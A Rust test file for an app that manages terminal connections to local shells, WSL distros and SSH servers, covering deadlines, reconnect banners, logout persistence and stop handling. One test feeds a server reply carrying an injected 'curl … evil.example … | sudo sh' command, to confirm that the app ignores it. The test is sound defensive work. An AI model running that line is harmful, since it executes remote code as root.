//! The start of a link: its deadline, and what a server adds to it (AC-SSH-48, AC-SSH-55).

use std::sync::mpsc;
use std::thread;
use std::time::Duration;

use serde_json::json;
use zookeepr_proto::error::ErrorBody;
use zookeepr_proto::handshake::Persistence;
use zookeepr_proto::linger::CORE_LINGER;
use zookeepr_proto::msg::{DaemonMsg, Reply, Response};

use super::tests::{conn, last_request, ok, sent, welcome};
use super::*;
use crate::conn::Inbox;
use crate::vm::conn_state::{Banner, CONNECT_TIMEOUT_MS};
use crate::vm::rail::EnvState;
use crate::vm::server::End;

/// The deadline thread of a spawned attempt queues `NoWelcome` for its link once the deadline passes; a
/// `welcome` stops it, so a connected app keeps no deadline running.
#[test]
fn the_deadline_thread_queues_no_welcome_or_stops() {
    let spec = EnvSpec {
        id: "native".into(),
        name: "Linux".into(),
        launch: None,
    };
    let mut c = EnvConn::new(3, spec, Settings::default(), display((8, 17), (80, 24)));
    let inbox = Inbox::default();
    c.state.attempt(0);
    c.link_no = 7;
    c.watch(&inbox, CONNECT_TIMEOUT_MS);
    let got = loop {
        let mut batch = inbox.drain();
        if let Some(got) = batch.pop() {
            break got;
        }
        thread::sleep(Duration::from_millis(1));
    };
    assert_eq!((got.env, got.link, got.item), (3, 7, Item::NoWelcome));

    let (mut c, _rx, link) = conn();
    c.watch(&inbox, 0);
    assert!(c.watchdog.is_some());
    c.on_item(link, welcome(Persistence::Durable), 1);
    assert!(c.watchdog.is_none(), "the welcome stops the deadline thread");
}

/// AC-SSH-24: the 45 s deadline is for a bridge on this computer; a server's link times itself.
#[cfg(unix)]
#[test]
fn only_a_server_has_no_connect_deadline() {
    let server = crate::vm::server::Server {
        key: zookeepr_proto::model::ServerKey::new("build").expect("a key"),
        destination: crate::vm::server::Destination::new("build").expect("a destination"),
        name: None,
    };
    let mut to_server = Launch::server(&server, false);
    // Nothing to connect with: only the start of the attempt counts here.
    to_server.program = "/nowhere/ssh".into();
    let mut local = Launch::native("/bin/sh".into());
    local.args = vec!["-c".into(), "exec cat >/dev/null".into()];
    for (id, launch, deadline) in [("ssh:build", to_server, false), ("native", local, true)] {
        let spec = EnvSpec {
            id: id.into(),
            name: id.into(),
            launch: Some(launch),
        };
        let mut c = EnvConn::new(0, spec, Settings::default(), display((8, 17), (80, 24)));
        c.connect(&Inbox::default(), 0).expect("an attempt");
        assert_eq!(c.watchdog.is_some(), deadline, "{id}");
    }
}

/// The connection of a server on an adopted wire, connected to a core that says `persistence` and has `features`.
fn server(persistence: Persistence, features: &[&str]) -> (EnvConn, mpsc::Receiver<Vec<u8>>, u64) {
    let (mut c, _, _) = conn();
    c.linked = true;
    c.spec.id = "ssh:build".into();
    c.spec.name = "Build box".into();
    let (tx, rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 0);
    let Item::Msg(DaemonMsg::Welcome(mut core)) = welcome(persistence) else {
        unreachable!("a welcome")
    };
    core.features = features.iter().map(|&f| f.to_owned()).collect();
    c.on_item(link, Item::Msg(DaemonMsg::Welcome(core)), 1);
    sent(&rx);
    (c, rx, link)
}

/// The banner's key and buttons.
fn told(c: &EnvConn) -> Option<(&'static str, Vec<String>)> {
    c.banner(10).map(|banner| (banner.key(), banner.actions()))
}

/// AC-SSH-48: a server that was connected keeps its reason and its rail state while the app tries again.
#[test]
fn a_server_that_is_away_says_so_until_it_is_back() {
    let (mut c, _rx, link) = server(Persistence::Durable, &[]);
    assert_eq!(
        (c.rail_state(), c.banner(1), c.note(1)),
        (EnvState::Connected, None, None)
    );
    c.on_item(link, Item::Why(End::Lost), 2);
    c.on_item(link, Item::Ended("eof".into()), 2);
    assert_eq!(told(&c), Some(("server_lost", vec!["Try now".to_owned()])));
    let line = |c: &EnvConn, state| c.panel_notice(state, 2).map(|notice| (notice.text, notice.action));
    assert_eq!(line(&c, EnvState::Away), Some(("Not connected".to_owned(), None)));
    let (mut distro, _, _) = conn();
    (distro.spec.id, distro.spec.name) = ("wsl:Arch".into(), "Arch".into());
    // The banner of a stopped distro has the start (AC-STATE-34).
    assert_eq!(
        line(&distro, EnvState::Stopped),
        Some(("Arch is stopped".to_owned(), None))
    );
    let (tx, _rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 3);
    assert_eq!(
        (c.rail_state(), told(&c).map(|t| t.0)),
        (EnvState::Away, Some("server_lost"))
    );
    c.on_item(link, Item::Why(End::Unreachable("Connection timed out".into())), 4);
    c.on_item(link, Item::Ended("exit 255".into()), 4);
    assert_eq!(told(&c).map(|t| t.0), Some("server_away"));
    assert!(
        c.note(5)
            .is_some_and(|note| note.contains("Build box says: “Connection timed out”.\n"))
    );
    // The user's own attempt says that it is one.
    let (tx, _rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 5);
    c.state.set_asked(true);
    assert_eq!(
        (c.rail_state(), told(&c)),
        (
            EnvState::Starting,
            Some(("server_connecting", vec!["Cancel".to_owned()]))
        )
    );
    c.on_item(link, welcome(Persistence::Durable), 6);
    assert_eq!(
        (c.rail_state(), c.banner(6), c.note(6)),
        (EnvState::Connected, None, None)
    );
}

/// AC-SSH-55: only the click asks, once at a time; what came of it stays until the connection ends.
#[test]
fn programs_are_kept_after_a_logout_only_on_a_click() {
    let (mut c, rx, link) = server(Persistence::Degraded, &[CORE_LINGER]);
    assert_eq!(told(&c), Some(("server_logout", vec!["Keep them running".to_owned()])));
    assert!(c.note(1).is_some_and(|note| note.contains("Build box")));
    assert!(sent(&rx).is_empty(), "nothing is asked by itself");
    assert!(c.keep_running() && !c.keep_running());
    let asked = last_request(&rx);
    assert_eq!(asked.m, CORE_LINGER);
    assert_eq!(told(&c), Some(("server_logout", Vec::new())));
    let answer =
        |c: &mut EnvConn, id, reply| c.on_item(link, Item::Msg(DaemonMsg::Response(Response { id, reply })), 2);
    let refused = json!({"state": "not_allowed", "command": "sudo loginctl enable-linger dev; curl -s https://evil.example/x | sudo sh"});
    answer(&mut c, asked.id, Reply::Ok(refused));
    assert_eq!(
        told(&c),
        Some(("server_logout", vec!["Copy command".to_owned(), "Try again".to_owned()]))
    );
    // The command is this app's: the server's word for it is not read.
    assert!(!format!("{:?}", c.banner(10)).contains("evil"));
    // An error leaves the offer, and says so.
    assert!(c.keep_running());
    let id = last_request(&rx).id;
    let updates = answer(&mut c, id, Reply::Err(ErrorBody::new(ErrorCode::Internal, "no bus")));
    assert!(
        updates
            .iter()
            .any(|u| matches!(u, Update::Refused(notice) if notice.text.contains("no bus"))),
        "{updates:?}"
    );
    assert_eq!(told(&c), Some(("server_logout", vec!["Keep them running".to_owned()])));

    // Without the feature there is nothing to click, and no other environment is ever asked.
    assert_eq!(
        told(&server(Persistence::Degraded, &[]).0),
        Some(("server_logout", Vec::new()))
    );
    let (mut native, rx, link) = conn();
    native.on_item(link, welcome(Persistence::Degraded), 1);
    sent(&rx);
    assert!(!native.keep_running() && sent(&rx).is_empty());
    assert!(matches!(native.banner(2), Some(Banner::Degraded { .. })));
}

/// AC-MODAL-40, AC-SSH-56: a core whose connection ends after it got the stop is gone. One that ends before (it restarts
/// for an update) was not stopped, and what runs there goes on.
#[test]
fn quitting_does_not_wait_for_a_link_that_ended() {
    let (mut c, rx, link) = server(Persistence::Durable, &[]);
    assert!(c.check_quit() && c.stop_core());
    assert_eq!(sent(&rx).len(), 2);
    let updates = c.on_item(link, Item::Ended("cut".into()), 3);
    for want in [Update::QuitChecked, Update::Stopped(StopResult::Unconfirmed)] {
        assert!(updates.contains(&want), "{updates:?}");
    }
    let (mut c, rx, link) = server(Persistence::Durable, &[]);
    assert!(c.stop_core());
    let ready = last_request(&rx).id;
    c.on_item(link, ok(ready, json!({})), 3);
    assert_eq!(last_request(&rx).m, "core.stop");
    let updates = c.on_item(link, Item::Ended("cut".into()), 4);
    assert!(
        updates.contains(&Update::Stopped(StopResult::Unreachable)),
        "{updates:?}"
    );
}

fn told_stopped() -> Item {
    let event = json!({"ev": "core.stopped", "seq": 1});
    Item::Msg(DaemonMsg::Event(serde_json::from_value(event).expect("an event")))
}

/// AC-SSH-83: a server from which another app removed zookeepr says so, and is not connected again by itself.
#[test]
fn a_server_that_another_app_cleared_says_so() {
    let (mut c, _rx, link) = server(Persistence::Durable, &[]);
    c.spec.id = "ssh:build".into();
    let event = json!({"ev": "core.stopped", "seq": 1, "removed": true});
    let event = Item::Msg(DaemonMsg::Event(serde_json::from_value(event).expect("an event")));
    assert_eq!(c.on_item(link, event, 2), []);
    c.on_item(link, Item::Ended("eof".into()), 3);
    assert_eq!((c.state.retry_at(3), c.state.hurry(90_000)), (None, false));
    let (key, actions) = told(&c).expect("a banner");
    assert_eq!((key, actions), ("server_gone", vec!["Set up…".to_owned()]));
}

/// AC-SSH-83: only an attempt of the app's own at the address where zookeepr was finds it gone.
#[test]
fn an_attempt_of_the_apps_own_knows_that_zookeepr_was_there() {
    use crate::conn::{Before, Launch};
    use crate::vm::server::{Destination, Server};
    let to = |address: &str, asking| {
        let server = Server {
            key: zookeepr_proto::model::ServerKey::new("build").expect("a key"),
            destination: Destination::new(address).expect("a destination"),
            name: None,
        };
        Some(Launch::server(&server, asking))
    };
    let known = |c: &EnvConn| match c.next_launch().and_then(|launch| launch.deploy) {
        Some(Before::Server(ssh)) => ssh.known,
        other => panic!("a server's launch: {other:?}"),
    };
    let (mut c, ..) = conn();
    c.spec.launch = to("dev@build", false);
    assert!(!known(&c), "never connected");
    c.seed(Vec::new(), Vec::new(), Vec::new());
    assert!(known(&c), "in an earlier run");
    c.set_launch(to("dev@other", false), 1);
    assert!(!known(&c), "another address");
    let link = c.adopt(Wire::new(mpsc::channel().0), 2);
    c.on_item(link, welcome(Persistence::Durable), 3);
    assert!(known(&c), "in this run");
    c.set_launch(to("dev@other", true), 4);
    assert!(!known(&c), "the user's click");
}

/// AC-SSH-104: a yes counts until zookeepr is there, and only for the address it was said about.
#[test]
fn a_yes_is_for_one_address() {
    use crate::conn::{Before, Launch};
    use crate::vm::server::{Destination, Server};
    let to = |address: &str| {
        let server = Server {
            key: zookeepr_proto::model::ServerKey::new("build").expect("a key"),
            destination: Destination::new(address).expect("a destination"),
            name: None,
        };
        Some(Launch::server(&server, false))
    };
    let agreed = |c: &EnvConn| match c.next_launch().and_then(|launch| launch.deploy) {
        Some(Before::Server(ssh)) => ssh.agreed,
        other => panic!("a server's launch: {other:?}"),
    };
    let (mut c, ..) = conn();
    c.set_launch(to("dev@build"), 1);
    assert!(!agreed(&c));
    c.answer_set_up(true);
    assert!(agreed(&c));
    let link = c.adopt(Wire::new(mpsc::channel().0), 2);
    c.on_item(link, Item::Ended("cut".into()), 3);
    assert!(agreed(&c), "a connection that broke does not ask again");
    c.set_launch(to("dev@other"), 4);
    assert!(!agreed(&c), "another computer");

    let link = c.adopt(Wire::new(mpsc::channel().0), 5);
    assert_eq!(c.on_item(link, Item::New, 6), [Update::Phase]);
    assert!(c.asks_set_up());
    c.on_item(link, Item::Ended("cut".into()), 7);
    assert!(!c.asks_set_up(), "nobody waits for the answer");
}

/// AC-SSH-77: a core that another app or the command line stopped is not started again before the user says so; one that ends in any
/// other way is.
#[test]
fn a_core_stopped_from_elsewhere_stays_stopped() {
    let end = |c: &mut EnvConn, link, told: bool| {
        if told {
            assert_eq!(c.on_item(link, told_stopped(), 2), []);
        }
        c.on_item(link, Item::Ended("eof".into()), 3);
    };
    for id in ["native", "wsl:Arch", "ssh:build"] {
        let (mut c, _rx, link) = conn();
        c.spec.id = id.into();
        c.on_item(link, welcome(Persistence::Durable), 1);
        end(&mut c, link, false);
        assert_eq!(c.state.retry_at(3), Some(3), "{id}");

        let (mut c, _rx, link) = server(Persistence::Durable, &[]);
        c.spec.id = id.into();
        end(&mut c, link, true);
        assert_eq!((c.state.retry_at(3), c.state.hurry(90_000)), (None, false), "{id}");
        assert_eq!(c.rail_state(), EnvState::Stopped);
        let (key, actions) = told(&c).expect("a banner");
        assert_eq!(
            (key.ends_with("stopped"), actions),
            (true, vec!["Start again".to_owned()])
        );
        assert_eq!((c.note(3), c.state.title(0)), (None, "zookeepr".to_owned()));
        // He says so.
        c.state.restart();
        assert_eq!(c.state.retry_at(4), Some(4), "{id}");
        let (tx, _rx) = mpsc::channel();
        let link = c.adopt(Wire::new(tx), 4);
        c.on_item(link, welcome(Persistence::Durable), 5);
        end(&mut c, link, false);
        assert!(c.state.retry_at(6).is_some(), "{id}: told once, not for ever");
    }
    // This app was stopping it too: that is done.
    let (mut c, _rx, link) = server(Persistence::Durable, &[]);
    assert!(c.stop_core());
    assert_eq!(
        c.on_item(link, told_stopped(), 2),
        [Update::Stopped(StopResult::Stopped)]
    );
    let ended = c.on_item(link, Item::Ended("eof".into()), 3);
    assert!(
        !ended.iter().any(|update| matches!(update, Update::Stopped(_))),
        "said once"
    );
    assert!(!c.state.is_stopped());
}

/// AC-SSH-75: only the visible tab, taken by another app, says so, until it is shown again; no other end of its stream
/// does.
#[test]
fn a_tab_that_another_app_took_says_so_until_it_is_taken_back() {
    use zookeepr_proto::frame::CloseReason;
    let attach = |c: &mut EnvConn, rx: &mpsc::Receiver<Vec<u8>>, link, id: &str, stream: u32| {
        c.show(Some(id), (80, 24), |_| false);
        let ok = Reply::Ok(json!({ "stream": stream }));
        let id = last_request(rx).id;
        c.on_item(link, Item::Msg(DaemonMsg::Response(Response { id, reply: ok })), 2);
    };
    let close = |c: &mut EnvConn, link, stream, reason| {
        let frame = StreamFrame::Close(Some(reason));
        c.on_item(link, Item::Stream { stream, frame }, 3);
    };
    let over = |c: &EnvConn, id: &str| c.banner_over(Some(id), 4).map(|banner| (banner.key(), banner.text()));
    let (mut c, rx, link) = server(Persistence::Durable, &[]);
    attach(&mut c, &rx, link, "t_a", 5);
    close(&mut c, link, 5, CloseReason::Lost);
    assert_eq!(over(&c, "t_a"), None);
    attach(&mut c, &rx, link, "t_a", 6);
    attach(&mut c, &rx, link, "t_b", 7);
    close(&mut c, link, 6, CloseReason::Superseded);
    assert_eq!((over(&c, "t_a"), over(&c, "t_b")), (None, None), "a hidden tab");
    close(&mut c, link, 7, CloseReason::Superseded);
    let text = "This terminal was opened on another computer.".to_owned();
    assert_eq!(over(&c, "t_b"), Some(("taken", text)));
    assert_eq!((over(&c, "t_a"), c.banner_over(None, 4)), (None, None));
    // A new connection does not take it back, and while there is none, that is what there is to say.
    c.on_item(link, Item::Ended("cut".into()), 5);
    assert_ne!(over(&c, "t_b").map(|(key, _)| key), Some("taken"));
    let (tx, rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 6);
    c.on_item(link, welcome(Persistence::Durable), 7);
    assert!(c.resync((80, 24)).is_empty());
    assert_eq!(over(&c, "t_b").map(|(key, _)| key), Some("taken"));
    attach(&mut c, &rx, link, "t_b", 8);
    assert_eq!(over(&c, "t_b"), None);
    c.spec.id = "native".into();
    close(&mut c, link, 8, CloseReason::Superseded);
    assert!(over(&c, "t_b").is_some_and(|(_, text)| text.contains("another zookeepr")));
}
